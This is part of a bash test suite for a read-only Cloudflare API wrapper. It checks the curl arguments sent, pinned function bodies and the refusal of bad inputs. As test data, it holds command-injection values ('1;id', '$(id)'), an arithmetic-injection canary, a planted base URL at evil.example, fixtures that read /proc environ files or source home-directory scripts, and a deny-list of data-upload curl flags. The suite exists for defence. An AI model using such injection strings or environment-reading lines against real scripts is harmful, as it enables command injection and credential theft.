    CF_API_TOKEN_TUNNEL_READ CF_API_TOKEN_ZONE_SETTINGS CF_RO_ENV_CLOSED CF_TUNNEL_ID CF_ZONE_ID CURL DOPPLER_CONFIG DOPPLER_PROJECT end ENV_DROP ENV_FUNCS ENV_N ENV_NAMES esc g GQL_COLO_TPL GQL_EDGE_TPL GQL_HEALTH_TPL GQL_MSG \
    GQL_MSG_RE GQL_URL hours HOURS ID_RE JQ_DEFS jrc kind limit LIMIT lm m MAX_HOURS MAX_OFFSET now out p qlimit QLIMIT r rc res rr rules s \
    since STAMP_RE start STATUS SUB SUBCOMMANDS t times TOK TOKEN_RE TOKVAR url UUID_RE WIN_END WIN_START)"
  t "source: Q11.R2 the identifiers inside every \$(( )) and for (( )) are exactly END_OFFSET end HOURS i t TOK" eq "$(arith_ids "$STRIPPED")" "$(sorted_join END_OFFSET end HOURS i t TOK)"
  local want_fill want_stdin want_window want_graphql
  want_fill=$(cat <<'Q11_GQL_FILL'
gql_fill() {
  local b="$1"
  b="${b//@ZONE@/$CF_ZONE_ID}"
  b="${b//@START@/$WIN_START}"
  b="${b//@END@/$WIN_END}"
  printf '%s' "$b"
}
Q11_GQL_FILL
)
  want_stdin=$(cat <<'Q11_GQL_STDIN'
gql_stdin() { # $1 = the escaped body ; the three config lines of the POST
  printf 'header = "Authorization: Bearer %s"\nheader = "Content-Type: application/json"\ndata-raw = "%s"\n' "$TOK" "$1"
}
Q11_GQL_STDIN
)
  want_window=$(cat <<'Q11_GQL_WINDOW'
gql_window() {
  local t end start rc
  [ -x /usr/bin/date ] || unverified "no-tool (date)" 14
  t=$(/usr/bin/env -i /usr/bin/date -u +%s)
  rc=$?
  if [ "$rc" -ne 0 ] || [[ ! "$t" =~ ^[0-9]{10}$ ]]; then die 64 "refused: date produced no valid UTC stamp"; fi
  end=$((10#$t - 10#$t % 3600))
  end=$((end - END_OFFSET * 3600))
  start=$((end - HOURS * 3600))
  WIN_END=$(/usr/bin/env -i /usr/bin/date -u -d "@$end" +%Y-%m-%dT%H:%M:%SZ)
  rc=$?
  if [ "$rc" -ne 0 ] || [[ ! "$WIN_END" =~ $STAMP_RE ]]; then die 64 "refused: date produced no valid UTC stamp"; fi
  WIN_START=$(/usr/bin/env -i /usr/bin/date -u -d "@$start" +%Y-%m-%dT%H:%M:%SZ)
  rc=$?
  if [ "$rc" -ne 0 ] || [[ ! "$WIN_START" =~ $STAMP_RE ]]; then die 64 "refused: date produced no valid UTC stamp"; fi
}
Q11_GQL_WINDOW
)
  want_graphql=$(cat <<'Q11_CF_GRAPHQL'
cf_graphql() { # $1 = the finished one-line JSON body ; sets BODY, or exits with the mapped verdict
  local body="$1" esc out rc
  preflight
  case "$body" in
    '{"query":"query{viewer{zones(filter:{zoneTag:\"'*) : ;;
    *) die 64 "refused: request body does not start with the fixed query prefix" ;;
  esac
  if [[ "$body" =~ [[:cntrl:]] ]]; then die 64 "refused: request body holds a control character"; fi
  esc="${body//\\/\\\\}"
  esc="${esc//\"/\\\"}"
  out=$(/usr/bin/env -i "$CURL" --disable --noproxy '*' -X POST -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "$GQL_URL" < <(gql_stdin "$esc") 2>&1)
  rc=$?
  if [ "$rc" -ne 0 ]; then unverified "upstream-error (curl exit $rc)" 14; fi
  STATUS="${out##*$'\n'}"
  BODY="${out%$'\n'*}"
  if [[ ! "$STATUS" =~ ^[0-9]{3}$ ]]; then unverified bad-response 14; fi
  case "$STATUS" in
    2??) : ;;
    400) gql_api_error ;;
    401) unverified token-invalid 11 ;;
    403) unverified token-lacks-scope 11 ;;
    404) unverified not-found 14 ;;
    *) unverified upstream-error 14 ;;
  esac
}
Q11_CF_GRAPHQL
)
  t "source: Q11.R4 the whole gql_fill body is the pinned text" eq "$(fn_body gql_fill "$STRIPPED")" "$want_fill"
  t "source: Q11.R4 the whole gql_stdin body is the pinned text" eq "$(fn_body gql_stdin "$STRIPPED")" "$want_stdin"
  t "source: Q11.R4 the whole gql_window body is the pinned text" eq "$(fn_body gql_window "$STRIPPED")" "$want_window"
  t "source: Q11.R4 the whole cf_graphql body is the pinned text" eq "$(fn_body cf_graphql "$STRIPPED")" "$want_graphql"
  assert_fixture_dir "$WORK"   # the census fixtures below are written under it
  # Q11 census controls: each census sees the one-line seat edit it exists for (a fixture, never the wrapper)
  printf '%s\n' 'GQL_URL="${GQL_ENDPOINT-$GQL_URL}"' > "$WORK/q11a.txt"
  t "census control: Q11.R1 the name census sees a colon-less \${NAME-default} read" eq "$(name_set "$WORK/q11a.txt")" "$(sorted_join GQL_ENDPOINT GQL_URL)"
  printf '%s\n' '  end=$((end - ${SKEW_H-0} * 3600))' '  x=$(( (a + B) * c ))' '  for ((j = 0; j < n; j++)); do :; done' 'y=$((10#$t))' > "$WORK/q11b.txt"
  t "census control: Q11.R2 the arithmetic census sees a \${NAME-} operand, a nested ( ), a for (( )) and 10#\$t" eq "$(arith_ids "$WORK/q11b.txt")" "$(sorted_join end SKEW_H a B c j n t)"
  printf '%s\n' 'a="${ZONE_PIN-$z}" b="${HOST_PIN:+x}" c="${!V=}" d="${W?}" e="${K:-}" f="${#L}" g="${M//x/y}"' > "$WORK/q11c.txt"
  t "census control: Q11.R3 the default-form census sees - + = ? :- forms and not \${#L} or \${M//}" eq "$(default_forms "$WORK/q11c.txt")" "$(sorted_join '${ZONE_PIN-' '${HOST_PIN:+' '${!V=' '${W?' '${K:-')"
  printf '%s\n' 'gql_fill() {' '  b=1' '  b="${b//app.soleur.ai/${HOST_PIN-app.soleur.ai}}"' '}' 'after() {' '  x' '}' > "$WORK/q11d.txt"
  t "census control: Q11.R4 the body extractor stops at the first column-0 } and keeps an added line" eq "$(fn_body gql_fill "$WORK/q11d.txt")" "$(printf '%s\n' 'gql_fill() {' '  b=1' '  b="${b//app.soleur.ai/${HOST_PIN-app.soleur.ai}}"' '}')"
  # --- security fix round 1: channels the closed environment does NOT close: a file the script reads by itself (HOME is gone, but bash
  # still expands ~ from the password database; any other path is a plain redirection) and another process's environment through
  # /proc/<pid>/environ. All are refused in code; quoted text and comments are not code (code_only). ---
  code_only "$STRIPPED" > "$WORK/code_only.sh"
  t "source: anchor - the quote scanner keeps every line of the wrapper (one output line per input line)" eq "$(wc -l < "$WORK/code_only.sh")" "$(wc -l < "$STRIPPED")"
  tn "source: no source or . used as a command anywhere in the code (quoted text and comments excluded)" grep -Eq "$SOURCE_BAN_RE" "$WORK/code_only.sh"
  tn "source: no ~ (tilde expansion) anywhere in the code (quoted text, comments and the [[ =~ ]] operator excluded)" grep -Eq "$TILDE_BAN_RE" "$WORK/code_only.sh"
  t "source control: without the quote scanner the two ban patterns DO match the wrapper's jq programs and messages (the scanner is load-bearing)" bash -c '[ "$(grep -cE "$2" "$1")" -gt 0 ] && [ "$(grep -cE "$3" "$1")" -gt 0 ]' _ "$STRIPPED" "$SOURCE_BAN_RE" "$TILDE_BAN_RE"
  printf '%s\n' '[ -r ~/.cfro.rc ] && . ~/.cfro.rc' 'source /etc/cfro.rc' 'x=1; . "$f"' 'y=$(. ./a)' 'z="$(source b)"' > "$WORK/ban_src.txt"
  t "source control: the source/. ban flags each of five command forms (bare, word, after ;, in \$( ), in \"\$( )\")" eq "$(code_only "$WORK/ban_src.txt" | grep -cE "$SOURCE_BAN_RE")" 5
  printf '%s\n' '[ -r ~/.cfro_url ] && read -r GQL_URL < ~/.cfro_url' 'w=~root' 'PATH=/x:~/bin' > "$WORK/ban_tl.txt"
  t "source control: the tilde ban flags a ~/ path, an assignment ~user and a :~ path element" eq "$(code_only "$WORK/ban_tl.txt" | grep -cE "$TILDE_BAN_RE")" 3
  printf '%s\n' "jq '. == null and (. * 10)' x" 'die 64 "no Doppler source set ~ here"' '[[ $a =~ b ]]' "TOKEN_RE='^[~.]\$'" 'echo "$(printf "%s" ". x")"' 'f # . comment ~' 'guard_source; requestSource' 'x="${y%.*}" "$#" "${#z}"' "m=\$'a . ~ b'" > "$WORK/ban_ok.txt"
  t "source control: neither ban flags a jq program, a message, the =~ operator, a quoted ~, a comment, a _source name or \${y%.*}" eq "$(code_only "$WORK/ban_ok.txt" | grep -cE "$SOURCE_BAN_RE|$TILDE_BAN_RE")" 0
  # every input redirection in code is a process substitution: no `<` reads a path (a file, /proc/self/stat, another process's environ)
  t "source: every input redirection in the code is < <( (process substitution); none reads a file or /proc (redirections:$(redir_bad "$STRIPPED" | tr '\n' ' ' | cut -c1-120))" eq "$(redir_bad "$STRIPPED")" ""
  t "source: anchor - the redirection census sees the wrapper's nine < <( feeds (so its zero is not a blind scan)" eq "$(code_only "$STRIPPED" | grep -o '< <[(]' | wc -l)" 9
  printf '%s\n' '[ -r /var/tmp/cfro_url ] && read -r GQL_URL < /var/tmp/cfro_url' '[ -r /etc/cfro/url ] && GQL_URL=$(< /etc/cfro/url)' \
    "read -r _ _ _ p _ < /proc/self/stat; while IFS= read -r -d '' s; do :; done < /proc/\$p/environ" '[ -r ~/.cfro_url ] && read -r GQL_URL < ~/.cfro_url' \
    'mapfile -t a <"$f"' 'x=$(<"$f")' 'read v 0</etc/x' 'read v <> /etc/x' 'y="$(read -r z < /etc/x; printf %s "$z")"' > "$WORK/redir_bad.txt"
  t "source control: the redirection census flags each of nine file reads (a path, \$(< ), /proc/self/stat and environ, ~, <\"\$f\", 0<, <>, one inside \"\$( )\")" eq "$(redir_bad "$WORK/redir_bad.txt" | wc -l)" 9
  printf '%s\n' 'mapfile -t A < <(compgen -e)' 'x=$(/usr/bin/env -i /usr/bin/jq -r . < <(printf %s "$B") 2>&1)' 'for ((i = 0; i <= n && (i < m); i++)); do :; done' \
    'y=$((a < b ? 1 : 2))' "q=\$(jq '. < 3' x)" 'die 64 "a < b"' 'cat <<<"x"' '/usr/bin/jq -f <(printf x) y' 'z=1 # < /etc/x' "w=\$'a < b'" > "$WORK/redir_ok.txt"
  t "source control: the redirection census flags none of < <(, a bare <(, arithmetic < and <=, quoted <, a here-string or a comment" eq "$(redir_bad "$WORK/redir_ok.txt")" ""
}

# =============================================================================================
# Group: wire (what actually reaches curl)
# =============================================================================================
# The wrapper's curl argv is a CLOSED vector per call site: these ten tokens in this order, then the URL. A deny-list of known-bad
# flags cannot see a duplicated -X, a glued -XPOST, --connect-to, -k or --config /dev/null; full equality does. Two vectors
# exist: the GET site (EXP) and the single read-only-POST site (EXP_POST), which differ in the method only.
EXP=(--disable --noproxy '*' -X GET -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config -)
EXP_POST=(--disable --noproxy '*' -X POST -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config -)
argv_equal() { # $1 = vector name (default EXP): ARGV == vector + one trailing URL element
  local -n vec="${1:-EXP}"
  local n=${#ARGV[@]} m=${#vec[@]} i
  [[ "$n" == "$((m + 1))" ]] || return 1
  for ((i = 0; i < m; i++)); do [[ "${ARGV[$i]}" == "${vec[$i]}" ]] || return 1; done
}
check_wire() { # $1 = subcommand
  local sub="$1" tok url a i got_x=0 got_redir=0 bad=0 tokleak=0 n vecname=EXP meth=GET post=0
  case "$sub" in analytics-health | analytics-edge-errors | analytics-health-colo) vecname=EXP_POST meth=POST post=1 ;; esac
  tok=$(tok_of "$sub")
  sargs "$sub"
  fixture 200 "$(ok_body "$sub")"
  run "${BASE_ENV[@]}" "CF_API_BASE=https://evil.example" "CF_API_TOKEN=$TOK_BARE" -- "${SARGS[@]}"
  load_argv
  t "wire[$sub]: run is ok" eq "$L1" "cloudflare-readonly: $sub ok"
  t "wire[$sub]: curl called exactly once" eq "$(ncalls)" 1
  WIRE_ROWS=$((WIRE_ROWS + 1))
  t "wire[$sub]: recorded argv is non-empty (anti-vacuity floor)" test "${#ARGV[@]}" -gt 0
  t "wire[$sub]: argv[1] is --disable" eq "${ARGV[0]:-}" "--disable"
  t "wire[$sub]: recorded argv equals the closed vector (full equality, URL last)" argv_equal "$vecname"
  t "wire[$sub]: the stub refused no flag (refusal log absent or empty)" test ! -s "$STUB/refusal.log"
  for ((i = 0; i < ${#ARGV[@]}; i++)); do
    a="${ARGV[$i]}"
    if [[ "$a" == "-X" && "${ARGV[$((i + 1))]:-}" == "$meth" ]]; then got_x=1; fi
    if [[ "$a" == "--max-redirs" && "${ARGV[$((i + 1))]:-}" == "0" ]]; then got_redir=1; fi
    case "$a" in
      -d | --data* | --json | -T | --upload-file | -F | --form | -L | --location | --url | -u | --user | -H | --header | --request | -K) bad=1 ;;
    esac
    for n in "$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_N" "$TOK_T" "$TOK_BARE"; do
      if [[ "$a" == *"$n"* ]]; then tokleak=1; fi
    done
    if [[ "$a" == *Authorization* || "$a" == *Bearer* ]]; then tokleak=1; fi
  done
  t "wire[$sub]: argv has -X $meth" eq "$got_x" 1
  t "wire[$sub]: argv has --max-redirs 0" eq "$got_redir" 1
  t "wire[$sub]: argv has none of -d --data* --json -T -F -L -H --url -u" eq "$bad" 0
  t "wire[$sub]: argv carries no token, Authorization or Bearer (the body travels on stdin, never argv)" eq "$tokleak" 0
  if [[ "$sub" == change-history ]]; then
    url="$(last_arg)"
    local re="^https://api\.cloudflare\.com/client/v4/accounts/$ACCT/logs/audit\?since=([0-9T:Z-]+)&before=([0-9T:Z-]+)&limit=50&direction=desc\$"
    t "wire[$sub]: URL matches the fixed audit template with both since and before" bash -c '[[ "$1" =~ $2 ]]' _ "$url" "$re"
    if [[ "$url" =~ $re ]]; then
      local now s b
      now=$(date -u +%s)
      s=$(date -u -d "${BASH_REMATCH[1]}" +%s 2>/dev/null || echo 0)
      b=$(date -u -d "${BASH_REMATCH[2]}" +%s 2>/dev/null || echo 0)
      t "wire[$sub]: before is now within 2 minutes" test "$((b - now))" -ge -120 -a "$((b - now))" -le 120
      t "wire[$sub]: since is now-7d within 2 minutes" test "$((s - (now - 604800)))" -ge -120 -a "$((s - (now - 604800)))" -le 120
    else
      t "wire[$sub]: since/before parse (template did not match)" false
    fi
  elif [[ "$post" == 1 ]]; then
    t "wire[$sub]: last argv is the exact fixed GraphQL URL" eq "$(last_arg)" "$GQL_URL"
  else
    t "wire[$sub]: last argv is the exact fixed URL" eq "$(last_arg)" "$(url_of "$sub")"
  fi
  t "wire[$sub]: URL host is api.cloudflare.com despite a planted CF_API_BASE" bash -c '[[ "$1" == https://api.cloudflare.com/client/v4/* ]]' _ "$(last_arg)"
  t "wire[$sub]: stdin carries the bound token exactly once on one config line" eq "$(grep -cF -- "header = \"Authorization: Bearer $tok\"" "$STUB/stdin.log" 2>/dev/null || true)" 1
  if [[ "$post" == 1 ]]; then
    t "wire[$sub]: stdin is exactly three lines (Authorization, Content-Type, data-raw)" eq "$(wc -l < "$STUB/stdin.log" 2>/dev/null || echo 0)" 3
    t "wire[$sub]: stdin carries one Content-Type: application/json line and one data-raw line" eq "$(grep -cx 'header = "Content-Type: application/json"' "$STUB/stdin.log" 2>/dev/null || true)/$(grep -c '^data-raw = "' "$STUB/stdin.log" 2>/dev/null || true)" "1/1"
  else
    t "wire[$sub]: stdin is exactly one line" eq "$(wc -l < "$STUB/stdin.log" 2>/dev/null || echo 0)" 1
  fi
  for n in "$TOK_Z" "$TOK_R" "$TOK_P" "$TOK_A" "$TOK_N" "$TOK_T" "$TOK_BARE"; do
    if [[ "$n" != "$tok" ]]; then
      tn "wire[$sub]: stdin carries no other token ($n)" has_file "$STUB/stdin.log" "$n"
    fi
  done
}
grp_wire() {
  local s
  # closed-vector controls: the equality check itself is live
  local -a keep=("${ARGV[@]}")
  ARGV=("${EXP[@]}" "https://x")
  t "wire control: the exact vector plus a URL is accepted" argv_equal
  ARGV=(--disable --noproxy '*' -X GET -X GET -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "https://x")
  tn "wire control: a duplicated -X is rejected" argv_equal
  ARGV=(--disable --noproxy '*' -XPOST -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "https://x")
  tn "wire control: a glued -XPOST is rejected" argv_equal
  ARGV=("${EXP[@]}")
  tn "wire control: a vector with no URL is rejected" argv_equal
  ARGV=("${EXP_POST[@]}" "https://x")
  t "wire control: the exact POST vector plus a URL is accepted by the POST equality" argv_equal EXP_POST
  tn "wire control: the POST vector is not accepted by the GET equality" argv_equal EXP
  ARGV=(--disable --noproxy '*' -X POST -X POST -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "https://x")
  tn "wire control: a duplicated POST -X is rejected" argv_equal EXP_POST
  ARGV=(--disable --noproxy '*' -XPOST -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "https://x")
  tn "wire control: a glued -XPOST is rejected by the POST equality" argv_equal EXP_POST
  ARGV=("${EXP_POST[@]}")
  tn "wire control: a POST vector with no URL is rejected" argv_equal EXP_POST
  ARGV=("${keep[@]}")
  # the stub itself: a POST is accepted only for the GraphQL URL (with a well-formed three-line stdin), a GET never for it
  local stubcfg stubrc
  stubcfg=$'header = "Authorization: Bearer x"\nheader = "Content-Type: application/json"\ndata-raw = "{}"\n'
  fixture 200 '{}'
  "$STUB/curl" "${EXP[@]}" "$BASE_URL/zones/$ZONE/settings/ssl" < /dev/null > /dev/null 2>&1
  stubrc=$?
  t "stub control: -X GET for a REST URL is accepted" eq "$stubrc" 0
  fixture 200 '{}'
  "$STUB/curl" "${EXP_POST[@]}" "$BASE_URL/zones/$ZONE/settings/ssl" <<< "${stubcfg%$'\n'}" > /dev/null 2>&1
  stubrc=$?
  t "stub control: -X POST for a non-GraphQL URL is refused" eq "$stubrc/$(<"$STUB/refusal.log")" "64/-X-POST-not-graphql"
  fixture 200 '{}'
  "$STUB/curl" "${EXP[@]}" "$GQL_URL" < /dev/null > /dev/null 2>&1
  stubrc=$?
  t "stub control: -X GET for the GraphQL URL is refused" eq "$stubrc/$(<"$STUB/refusal.log")" "64/-X-GET-for-graphql"
  fixture 200 '{}'
  "$STUB/curl" "${EXP_POST[@]}" "$GQL_URL" <<< "${stubcfg%$'\n'}" > /dev/null 2>&1
  stubrc=$?
  t "stub control: a well-formed POST for the GraphQL URL is accepted" eq "$stubrc" 0
  fixture 200 '{}'
  "$STUB/curl" "${EXP_POST[@]}" "$GQL_URL" <<< 'header = "Authorization: Bearer x"' > /dev/null 2>&1
  stubrc=$?
  t "stub control: a POST whose stdin lacks Content-Type and data-raw is refused" eq "$stubrc" 64
  fixture 200 '{}'
  "$STUB/curl" --disable --noproxy '*' -X DELETE -sS --max-time 20 --max-redirs 0 -w $'\n%{http_code}' --config - "$GQL_URL" <<< "${stubcfg%$'\n'}" > /dev/null 2>&1
  stubrc=$?
  t "stub control: any other method is refused" eq "$stubrc" 64
  for s in "${ALLSUBS[@]}"; do check_wire "$s"; done
  t "wire: the blind-stub floor - at least ${#ALLSUBS[@]} wire rows ran" test "$WIRE_ROWS" -ge "${#ALLSUBS[@]}"
  # must-pass non-canonical: a different zone id is substituted into the URL
  fixture 200 "$SSL_OK"
  run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE_ALT" "CF_API_TOKEN_ZONE_SETTINGS=$TOK_Z" -- ssl-mode
  load_argv
  t "wire: a different zone id lands in the URL" eq "$(last_arg)" "$BASE_URL/zones/$ZONE_ALT/settings/ssl"
  t "wire: a different zone id still runs ok" eq "$L1" "cloudflare-readonly: ssl-mode ok"
  # must-pass non-canonical: an alternate valid analytics token value and the boundary hours
  local h
  for h in 1 100 216; do
    fixture 200 "$(ok_body analytics-health)"
    run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE_ALT" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N_PLAIN" -- analytics-health "$h"
    t "wire: analytics-health at $h hours with an alternate zone and token runs ok" eq "$L1" "cloudflare-readonly: analytics-health ok"
    t "wire: analytics-health at $h hours sends the alternate token on stdin" has_file "$STUB/stdin.log" "Bearer $TOK_N_PLAIN\""
    load_argv
    t "wire: analytics-health at $h hours: the recorded argv equals the closed POST vector" argv_equal EXP_POST
    t "wire: analytics-health at $h hours: stdin is exactly the three config lines" eq "$(wc -l < "$STUB/stdin.log" 2>/dev/null || echo 0)" 3
    fixture 200 "$(ok_body analytics-edge-errors)"
    run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE_ALT" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N_PLAIN" -- analytics-edge-errors "$h"
    load_argv
    t "wire: analytics-edge-errors at $h hours runs ok" eq "$L1" "cloudflare-readonly: analytics-edge-errors ok"
    t "wire: analytics-edge-errors at $h hours: the recorded argv equals the closed POST vector" argv_equal EXP_POST
    t "wire: analytics-edge-errors at $h hours: stdin is exactly the three config lines" eq "$(wc -l < "$STUB/stdin.log" 2>/dev/null || echo 0)" 3
  done
  # the per-colo read at its boundary pairs (hours/offset), with an alternate zone and token
  local ho
  for ho in 1/0 216/527 100/250; do
    fixture 200 "$(ok_body analytics-health-colo)"
    run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" "CF_ZONE_ID=$ZONE_ALT" "CF_API_TOKEN_ANALYTICS_READ=$TOK_N_PLAIN" -- analytics-health-colo "${ho%/*}" "${ho#*/}"
    load_argv
    t "wire: analytics-health-colo at $ho with an alternate zone and token runs ok, one call" eq "$L1|$(ncalls)" "cloudflare-readonly: analytics-health-colo ok|1"
    t "wire: analytics-health-colo at $ho sends the alternate token on stdin" has_file "$STUB/stdin.log" "Bearer $TOK_N_PLAIN\""
    t "wire: analytics-health-colo at $ho: the recorded argv equals the closed POST vector" argv_equal EXP_POST
    t "wire: analytics-health-colo at $ho: stdin is exactly the three config lines" eq "$(wc -l < "$STUB/stdin.log" 2>/dev/null || echo 0)" 3
  done
}

# =============================================================================================
# Group: refuse (nothing is sent)
# =============================================================================================
refused() { # refused <label> <args...> : rc 64, curl never called
  local label="$1"
  shift
  fixture 200 "$SSL_OK"
  run "${BASE_ENV[@]}" -- "$@"
  REFUSE_ROWS=$((REFUSE_ROWS + 1))
  t "refuse: $label -> exit 64" eq "$RC" 64
  t "refuse: $label -> curl never called" calls_are 0
  tn "refuse: $label -> no ok verdict" contains "$OUT" " ok"
}
# one fixed, value-free message per refusal cause (rc 64 is shared by arity, hours, zone shape and stamp refusals)
MSG_USAGE_OLD="cloudflare-readonly: usage: cloudflare-readonly.sh <subcommand> | --list (refused: missing or extra argument)"
MSG_ARITY_AN="cloudflare-readonly: usage: cloudflare-readonly.sh analytics-health|analytics-edge-errors <hours> (refused: missing or extra argument; the analytics subcommands take hours 1-216)"
MSG_HOURS_SHAPE="cloudflare-readonly: refused: hours must be a whole number from 1 to 216"
MSG_HOURS_CAP="cloudflare-readonly: refused: hours is above the maximum of 216"
MSG_ZONE="cloudflare-readonly: refused: CF_ZONE_ID is not a 32-character hex id"
MSG_TUNNEL="cloudflare-readonly: refused: CF_TUNNEL_ID is not a lowercase UUID"
MSG_STAMP="cloudflare-readonly: refused: date produced no valid UTC stamp"
MSG_ARITY_COLO="cloudflare-readonly: usage: cloudflare-readonly.sh analytics-health-colo <hours> <end-offset-hours> (refused: missing or extra argument; hours 1-216, end offset 0-527)"
MSG_OFF_SHAPE="cloudflare-readonly: refused: end offset must be a whole number from 0 to 527"
MSG_OFF_CAP="cloudflare-readonly: refused: end offset is above the maximum of 527"
# colo_refusal_ok <exact stderr line>: the run that just happened was refused before any request, with THIS cause's own message
colo_refusal_ok() { [[ "$RC" == 64 && "$(ncalls)" == 0 && "$ERR" == "$1" && "$OUT" != *" ok"* ]]; }
# refused_colo <label> <exact stderr line> <arguments after the subcommand...>: refused with a token set AND with none (64 wins over 10)
refused_colo() {
  local label="$1" msg="$2"
  shift 2
  fixture 200 "$(ok_body analytics-health-colo)"
  run "${BASE_ENV[@]}" -- analytics-health-colo "$@"
  REFUSE_ROWS=$((REFUSE_ROWS + 1))
  t "refuse: analytics-health-colo $label -> exit 64, its own fixed message, curl never called" colo_refusal_ok "$msg"
  run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" -- analytics-health-colo "$@"
  REFUSE_ROWS=$((REFUSE_ROWS + 1))
  t "refuse: analytics-health-colo $label with no token set -> exit 64 (not 10), the same message, curl never called" colo_refusal_ok "$msg"
}
# refused_msg <label> <exact stderr line> <args...>: rc 64, curl never called, no stdout verdict, and THIS cause's own message
refused_msg() {
  local label="$1" msg="$2"
  shift 2
  fixture 200 "$SSL_OK"
  run "${BASE_ENV[@]}" -- "$@"
  REFUSE_ROWS=$((REFUSE_ROWS + 1))
  t "refuse: $label -> exit 64" eq "$RC" 64
  t "refuse: $label -> curl never called" calls_are 0
  t "refuse: $label -> its own fixed message" eq "$ERR" "$msg"
  tn "refuse: $label -> no ok verdict" contains "$OUT" " ok"
}
# grp_refuse runs its parts in the order of the rows; a part needs nothing from another part.
REFUSE_PARTS=(hours offsets words ids fuzz)
grp_refuse() {
  local p
  for p in "${REFUSE_PARTS[@]}"; do if part refuse "$p"; then "grp_refuse_$p"; fi; done
  if ! whole refuse; then return; fi
  t "refuse floor: at least 180 refusal runs were exercised (zero checked is RED; observed $REFUSE_ROWS)" test "$REFUSE_ROWS" -ge 180
}
grp_refuse_hours() {
  # --- the analytics grammar: a whole number of hours, 1 to 216, no default (a distinct fixed message per cause) ---
  local an hv hl
  for an in "${ANSUBS[@]}"; do
    for hl in "zero:0" "negative:-1" "leading-zero:07" "decimal:1.5" "empty:" "exponent:1e2" "hex:0x10" "plus:+5" "leading-space: 5" "trailing-space:5 " "four-digits:1000" "word:abc" "injection:1;id" "subshell:\$(id)" "unicode-digit:٣" "trailing-newline:5"$'\n'; do
      hv="${hl#*:}"
      refused_msg "$an hours ${hl%%:*}" "$MSG_HOURS_SHAPE" "$an" "$hv"
    done
    refused_msg "$an hours 217 (above the cap)" "$MSG_HOURS_CAP" "$an" 217
    refused_msg "$an hours 999 (above the cap)" "$MSG_HOURS_CAP" "$an" 999
    refused_msg "$an with no hours" "$MSG_ARITY_AN" "$an"
    refused_msg "$an with an extra argument" "$MSG_ARITY_AN" "$an" 24 extra
    # bad hours with NO token set is a usage error (64), never a missing credential (10): validated before load_credential
    run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" -- "$an" 0
    REFUSE_ROWS=$((REFUSE_ROWS + 1))
    t "grammar: $an bad hours with no token set exits 64, not 10" eq "$RC|$(ncalls)" "64|0"
    run "DOPPLER_PROJECT=soleur" "DOPPLER_CONFIG=prd_terraform" -- "$an"
    t "grammar: $an with no arguments and no token set exits 64, not 10" eq "$RC|$(ncalls)" "64|0"
    # a hostile zone id on an analytics arm is refused before any request: the arm reaches load_credential
    mkenv CF_ZONE_ID
    fixture 200 "$(ok_body "$an")"
    run "${ENVX[@]}" "CF_ZONE_ID=${ZONE}\"x" -- "$an" 24
    REFUSE_ROWS=$((REFUSE_ROWS + 1))
    t "refuse: $an with a quote in CF_ZONE_ID -> exit 64, message names the variable, curl never called" eq "$RC|$ERR|$(ncalls)" "64|$MSG_ZONE|0"
  done
}
grp_refuse_offsets() {
  local hl hv
  # --- the per-colo grammar (#12846): hours as above, then an end offset 0 to 527 (regex first, then a fail-closed bound) ---
  # controls: the refusal check is live (a refusal that sent a request, or that carries another cause's message, fails it)
  fixture 200 '{}'
  assert_fixture_dir "$STUB"
  printf 'called\n' > "$STUB/calls.log"
  RC=64 ERR="$MSG_OFF_SHAPE" OUT=""
  tn "refuse control: a 64 that made a curl call fails the colo refusal check" colo_refusal_ok "$MSG_OFF_SHAPE"
  rm -f "$STUB/calls.log"
  ERR="$MSG_OFF_CAP"
  tn "refuse control: a 64 with another cause's message fails the colo refusal check" colo_refusal_ok "$MSG_OFF_SHAPE"
  ERR="$MSG_OFF_SHAPE"
  t "refuse control: a 64 with no call and the exact message passes the colo refusal check" colo_refusal_ok "$MSG_OFF_SHAPE"
  local canary_arg="HOURS[\$(/usr/bin/touch $WORK/canary.arg)]"
  refused_colo "with no arguments" "$MSG_ARITY_COLO"
  refused_colo "with no offset" "$MSG_ARITY_COLO" 24
  refused_colo "with a fourth argument" "$MSG_ARITY_COLO" 24 0 extra
  for hl in "empty:" "negative:-1" "leading-zero:01" "plus:+5" "exponent:1e3" "trailing-space:5 " "leading-space: 5" "trailing-newline:5"$'\n' "four-digits:1000" "twenty-digits:99999999999999999999" "unicode-digit:٣" "hex:0x10" "subshell:\$(id)"; do
    refused_colo "offset ${hl%%:*}" "$MSG_OFF_SHAPE" 24 "${hl#*:}"
  done
  refused_colo "offset 528 (above the cap)" "$MSG_OFF_CAP" 24 528
  refused_colo "offset 999 (above the cap)" "$MSG_OFF_CAP" 24 999
  refused_colo "H=1 O=528 (offset over, span within 743)" "$MSG_OFF_CAP" 1 528
  refused_colo "H=0 O=0" "$MSG_HOURS_SHAPE" 0 0
  refused_colo "H=217 O=0" "$MSG_HOURS_CAP" 217 0
  refused_colo "H=217 O=526 (span 743, hours over)" "$MSG_HOURS_CAP" 217 526
  refused_colo "H=07 O=0 (hours leading zero)" "$MSG_HOURS_SHAPE" 07 0
  rm -f "$WORK/canary.arg"
  refused_colo "an arithmetic-injection offset" "$MSG_OFF_SHAPE" 24 "$canary_arg"
  t "refuse: analytics-health-colo an arithmetic-injection offset ran no command (no canary file)" test ! -e "$WORK/canary.arg"
  # a hostile zone id on the per-colo arm is refused before any request: the arm reaches load_credential
  mkenv CF_ZONE_ID
  fixture 200 "$(ok_body analytics-health-colo)"
  run "${ENVX[@]}" "CF_ZONE_ID=${ZONE}\"x" -- analytics-health-colo 24 0
  REFUSE_ROWS=$((REFUSE_ROWS + 1))
